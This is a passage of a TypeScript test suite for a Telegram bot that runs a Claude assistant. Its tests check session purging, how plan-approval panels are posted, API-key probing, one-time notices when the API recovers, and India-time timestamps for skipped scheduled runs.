  const dir = await mkdtemp(path.join(tmpdir(), 'tg-review-sessions-'));
  const store = await StateStore.open(path.join(dir, 'state.json'));
  const catalog = new SessionCatalog(store, new ChatArchive(path.join(dir, 'chats'), []), []);
  const later = new Date(Date.now() + 60_000).toISOString();
  store.data.conversations = Array.from({ length: 60 }, (_, i) => ({ id: 'c' + i, project: 'default', updatedAt: new Date(Date.now() - i).toISOString(), ...(i < 2 ? { trashedAt: new Date().toISOString(), purgeAt: later } : {}) }));
  store.data.bindings = Object.assign(Object.create(null), { c1: 'c0' });
  let maps = 0; const list = store.data.conversations;
  store.data.conversations = new Proxy(list, { get(target, key, receiver) { if (key === 'map') maps++; return Reflect.get(target, key, receiver); } });
  const grouped = catalog as unknown as { trashList(all?: boolean): unknown[] };
  const realTrash = grouped.trashList.bind(catalog); let scans = 0;
  grouped.trashList = (all?: boolean) => { scans++; return realTrash(all); };
  assert.equal(await catalog.purgeExpired(new Date()), 0); assert.equal(scans, 0, 'no due deadline: no scan');
  maps = 0; assert.equal(realTrash(true).length, 1); assert.ok(maps <= 2, `one id map per grouping, not one per conversation (${maps})`);
  assert.equal(await catalog.purgeExpired(new Date(Date.now() + 120_000)), 1); assert.equal(scans, 1);
  assert.ok(!store.data.conversations!.some(c => c.id === 'c0' || c.id === 'c1'), 'both versions purged');
});

// ---- Finding 10: task panels never edit the message of a button being handled ----

test('finding 10: a plan panel posted while a button press is handled is a new message; the pressed panel is edited', async () => {
  const proceed = gate(), helpShown = gate(), releaseHelp = gate();
  let decision: unknown;
  const { bot, panels, sender, tap } = await setup({ async run(request, emit, abort) {
    await emit({ type: 'session', id: 'plan-1' }); await waitOr(proceed.promise, abort.signal);
    decision = await request.planApproval!('Step 1', abort.signal);
    return { text: 'Planned', session: 'plan-1', cumulativeCost: 0 };
  } });
  sender.panelHook = async text => { if (/^Your Claude assistant/.test(text)) { helpShown.open(); await releaseHelp.promise; } };
  await bot.handle(message('/plan make a sheet'));
  await until(() => !!internals(bot).conversation, 'started');
  const pressing = tap('help', 70);
  await helpShown.promise; proceed.open();
  await until(() => panels.some(p => /Approve this plan/.test(p.text)), 'plan panel shown');
  releaseHelp.open(); await pressing;
  assert.equal(panels.find(p => /Approve this plan/.test(p.text))!.editId, undefined, 'the plan panel never replaces the pressed message');
  assert.equal(panels.find(p => /^Your Claude assistant/.test(p.text))!.editId, 70, 'the pressed panel is still edited in place');
  const token = panels.find(p => /Approve this plan/.test(p.text))!.buttons.flat().find(b => b.callback_data.startsWith('planok '))!.callback_data.split(' ')[1];
  await tap('planok ' + token); await bot.idle();
  assert.deepEqual(decision, { approved: true });
});

// ---- Finding 12: one "API works again" notice ----

test('finding 12: a key check and the retry timer resuming together give one notice and one re-run', async () => {
  const prompts: string[] = [];
  const { bot, store, replies } = await setup({ async run(r, emit) { prompts.push(r.prompt); await emit({ type: 'session', id: 'x' + prompts.length }); return { text: 'ok', session: 'x' + prompts.length, cumulativeCost: 0 }; } });
  await bot.automation.enqueue({ kind: 'agent', project: 'default', chatKey: 'c', prompt: 'saved job', interactive: true, apiRetry: { kind: 'overloaded', attempts: 1, savedAt: new Date().toISOString() } });
  await bot.automation.setPaused(true, 'api:overloaded', new Date(Date.now() - 1000).toISOString());
  const resume = internals(bot).resumeAfterApiPause.bind(bot);
  await Promise.all([resume('check'), resume('check'), bot.tick()]); await bot.idle();
  assert.equal(replies.filter(r => /Claude API works again|Retrying your saved task/.test(r)).length, 1, replies.join(' | '));
  assert.equal(prompts.length, 1); assert.equal(store.data.queuePaused, false);
});

// ---- Finding 13: key checks use the configured model; an unknown model is not a key failure ----

test('finding 13: key checks probe the configured model, and a model 404 means the key itself works', async () => {
  const bodies: { model: string }[] = [];
  const fetcher = (async (_url: unknown, init: RequestInit) => { bodies.push(JSON.parse(init.body as string)); return new Response(JSON.stringify({ type: 'error', error: { type: 'not_found_error', message: 'model: claude-opus-5-5' } }), { status: 404 }); }) as typeof fetch;
  assert.deepEqual(await messageProbe(undefined, fetcher)('sk-ant-private', new AbortController().signal, 'claude-opus-5-5'), { ok: true });
  assert.equal(bodies[0].model, 'claude-opus-5-5');
  const dir = await mkdtemp(path.join(tmpdir(), 'tg-review-keys-'));
  const config = loadConfig({ TELEGRAM_BOT_TOKEN: '123456:abcdefghijklmnopqrstuvw', TELEGRAM_OWNER_ID: '123', ANTHROPIC_API_KEY: 'sk-ant-one', CLAUDE_MODEL: 'sonnet', DATA_DIR: dir });
  const store = await StateStore.open(path.join(dir, 'state.json')); const models: (string | undefined)[] = [];
  const pool = new KeyPool(config, store, async (_key, _signal, model) => { models.push(model); return { ok: true }; });
  await pool.initialize(); await pool.checkDue();
  assert.deepEqual(models, [config.model]); assert.match(config.model, /^claude-sonnet-/);
  assert.equal(pool.list()[0].status, 'healthy');
});

// ---- Finding 14: one skip notice per streak, in India time ----

test('finding 14: overlapping schedule runs give one notice per skip streak, with IST times', async () => {
  const { bot, store, replies } = await setup();
  await bot.automation.setPaused(true, 'api:billing_error');
  const start = new Date('2026-11-01T00:00:00Z');
  const s = await bot.automation.createSchedule({ name: 'Hourly', kind: 'reminder', prompt: 'ping', project: 'default', intervalMinutes: 60 }, start);
  await bot.automation.tick(new Date('2026-11-01T01:00:01Z'));
  for (let h = 2; h <= 6; h++) await bot.automation.tick(new Date(`2026-11-01T0${h}:00:02Z`));
  assert.equal(s.skippedRuns, 5);
  const notices = replies.filter(r => /skipped its run/.test(r));
  assert.equal(notices.length, 1, 'one notice for the whole pause');
  assert.match(notices[0], /at 1\/11\/2026, 07:30:01 IST because the previous run is still queued or running\. Further skips are not announced/);
  assert.doesNotMatch(notices[0], /Z\b|UTC/);
  // The queued run finishes; the next overlap starts a new streak with one new notice.
  const queued = store.data.tasks!.find(t => t.scheduleId === s.id)!; await bot.automation.finish(queued.id, 'completed');
  await bot.automation.tick(new Date('2026-11-01T07:00:03Z'));
  await bot.automation.tick(new Date('2026-11-01T08:00:04Z')); await bot.automation.tick(new Date('2026-11-01T09:00:05Z'));
  assert.equal(replies.filter(r => /skipped its run/.test(r)).length, 2);
  assert.equal(istTime('2026-11-01T01:00:00Z'), '1/11/2026, 06:30:00 IST');
  assert.equal(istTime('2026-11-01T01:00:00Z', true), '01 Nov 2026, 06:30 IST');
});

test('finding 14: the saved-chats list shows India time instead of UTC', async () => {
  const { bot, store, panels } = await setup();
  store.data.conversations!.push({ id: 'chat-1', project: 'default', updatedAt: '2026-11-30T10:00:00.000Z', title: 'Bills' });
  await bot.handle(message('/session'));
  assert.match(panels.at(-1)!.text, /30 Nov 2026, 15:30 IST/); assert.doesNotMatch(panels.at(-1)!.text, /UTC/);
});

test('finding 10: a task started from a button (Retry) posts its own panels as new messages', async () => {
  let runs = 0;
  const { bot, panels, tap } = await setup({ async run(request, emit, abort) {
    runs++; await emit({ type: 'session', id: 'retry-plan-' + runs });
    if (runs === 1) throw new AgentError('Claude stopped (error_during_execution).');
    await request.planApproval!('Step 1', abort.signal);
    return { text: 'Planned', session: 'retry-plan-' + runs, cumulativeCost: 0 };
  } });
  await bot.handle(message('plan the sheet')); await bot.idle();
  const failed = bot.automation.taskView().tasks[0]!;
  await tap('taskconfirm ' + failed.id, 500);
  await until(() => panels.some(p => /Approve this plan/.test(p.text)), 'plan panel of the retried task');
  assert.equal(panels.find(p => /Approve this plan/.test(p.text))!.editId, undefined);
  assert.ok(panels.some(p => /^Tasks ·/.test(p.text) && p.editId === 500), 'the queue view answering the tap edits the pressed message');
  const token = panels.find(p => /Approve this plan/.test(p.text))!.buttons.flat().find(b => b.callback_data.startsWith('planok '))!.callback_data.split(' ')[1];
  await tap('planok ' + token); await bot.idle();
});
}
